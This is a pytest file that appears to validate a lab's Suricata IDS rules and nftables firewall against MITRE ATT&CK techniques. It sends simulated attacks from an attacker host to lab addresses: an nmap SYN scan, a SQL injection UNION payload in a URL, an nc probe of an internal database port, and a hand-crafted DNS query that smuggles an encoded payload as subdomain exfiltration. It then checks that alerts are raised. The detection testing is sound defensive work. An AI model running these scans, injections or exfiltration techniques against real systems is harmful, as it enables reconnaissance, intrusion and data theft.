import time
from attacks import fetch_new_eve_events, get_eve_line_count, has_alert_sid, ssh_run


def test_t1046_syn_scan():
    # t1046: syn scan from attacker -> dmz-web
    offset = get_eve_line_count()
    res = ssh_run("red-attacker", "sudo nmap -sS -Pn -p 20-100 10.50.10.10")
    assert res.returncode == 0, res.stderr
    events = fetch_new_eve_events(offset)
    assert has_alert_sid(events, 1000001), "missed sid 1000001 (t1046 syn scan)"


def test_t1190_web_exploit_sqli():
    # t1190: sqli payload in http uri
    offset = get_eve_line_count()
    res = ssh_run(
        "red-attacker",
        "curl -s -o /dev/null -w '%{http_code}' 'http://10.50.10.10/search?q=1%20UNION%20SELECT%201,2,3'",
    )
    assert res.stdout.strip() == "200"
    events = fetch_new_eve_events(offset)
    assert has_alert_sid(events, 1000002), "missed sid 1000002 (t1190 sqli)"


def test_t1021_lateral_movement_blocked():
    # t1021: attacker -> internal-db:5432 must be dropped + logged by nftables
    ts_res = ssh_run("edge-gw-ids", "date '+%Y-%m-%d %H:%M:%S'")
    since_ts = ts_res.stdout.strip()

    res = ssh_run("red-attacker", "nc -zv -w 2 10.50.20.10 5432")
    assert res.returncode != 0, "expected direct connection to internal-db:5432 to be blocked"

    time.sleep(1.0)
    log_res = ssh_run(
        "edge-gw-ids",
        f"sudo journalctl -k --since '{since_ts}' --no-pager | grep 'NFT_DROP_FWD:'",
    )
    assert "DST=10.50.20.10" in log_res.stdout and "DPT=5432" in log_res.stdout, (
        f"expected NFT_DROP_FWD log for 10.50.20.10:5432, got: {log_res.stdout}"
    )


def test_t1048_003_dns_exfiltration():
    # t1048.003: long subdomain dns query from dmz-web
    offset = get_eve_line_count()
    payload = "MFRGGZDFMZTWQ2LKNNWG23TPO5UXI43VMF2GQ33N"
    ssh_run(
        "dmz-web",
        f"python3 -c \"import socket; s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.sendto(b'\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00' + bytes([len('{payload}')]) + b'{payload}\\x05exfil\\x05local\\x00\\x00\\x01\\x00\\x01', ('10.50.10.1', 53))\"",
    )
    events = fetch_new_eve_events(offset)
    assert has_alert_sid(events, 1000004), "missed sid 1000004 (t1048.003 dns exfil)"


def test_t1071_anomalous_tls_ja4():
    # t1071: python tls client to local sinkhole on gw -> sid 1000005 + ja3/ja4 in eve.json
    offset = get_eve_line_count()

    cert_res = ssh_run(
        "edge-gw-ids",
        "openssl req -x509 -newkey rsa:2048 -keyout /tmp/k.pem -out /tmp/c.pem "
        "-days 1 -nodes -subj '/CN=sinkhole.local' 2>/dev/null",
    )
    assert cert_res.returncode == 0, cert_res.stderr

    # nohup + stdio redirect so ssh returns immediately while sinkhole listens
    sinkhole_cmd = (
        "nohup timeout 10 python3 -c \"import ssl,socket; "
        "ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); "
        "ctx.load_cert_chain('/tmp/c.pem','/tmp/k.pem'); "
        "s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); "
        "s.bind(('10.50.10.1',8443)); s.listen(1); "
        "c,_=s.accept(); tls=ctx.wrap_socket(c,server_side=True); tls.recv(64); tls.close(); s.close()\" "
        ">/dev/null 2>&1 </dev/null &"
    )
    ssh_run("edge-gw-ids", sinkhole_cmd)
    time.sleep(1.0)

    res = ssh_run(
        "dmz-web",
        "python3 -c \"import ssl,socket; ctx=ssl._create_unverified_context(); "
        "s=ctx.wrap_socket(socket.socket(), server_hostname='sinkhole.local'); "
        "s.connect(('10.50.10.1', 8443)); s.sendall(b'ping'); s.close()\"",
    )
    assert res.returncode == 0, res.stderr

    events = fetch_new_eve_events(offset, wait_s=2.5)
    assert has_alert_sid(events, 1000005), "missed sid 1000005 (t1071 outbound tls)"
    fingerprint_logged = any(
        ev.get("event_type") == "tls"
        and ("ja4" in ev.get("tls", {}) or "ja3" in ev.get("tls", {}))
        for ev in events
    )
    assert fingerprint_logged, "expected tls ja3/ja4 fingerprint in eve.json"


def test_negative_normal_health_check():
    # normal /health request shouldn't trigger any alerts
    offset = get_eve_line_count()
    res = ssh_run("red-attacker", "curl -s -o /dev/null -w '%{http_code}' http://10.50.10.10/health")
    assert res.stdout.strip() == "200"

    events = fetch_new_eve_events(offset)
    alerts = [ev for ev in events if ev.get("event_type") == "alert"]
    assert len(alerts) == 0, f"false positive alerts on /health: {alerts}"
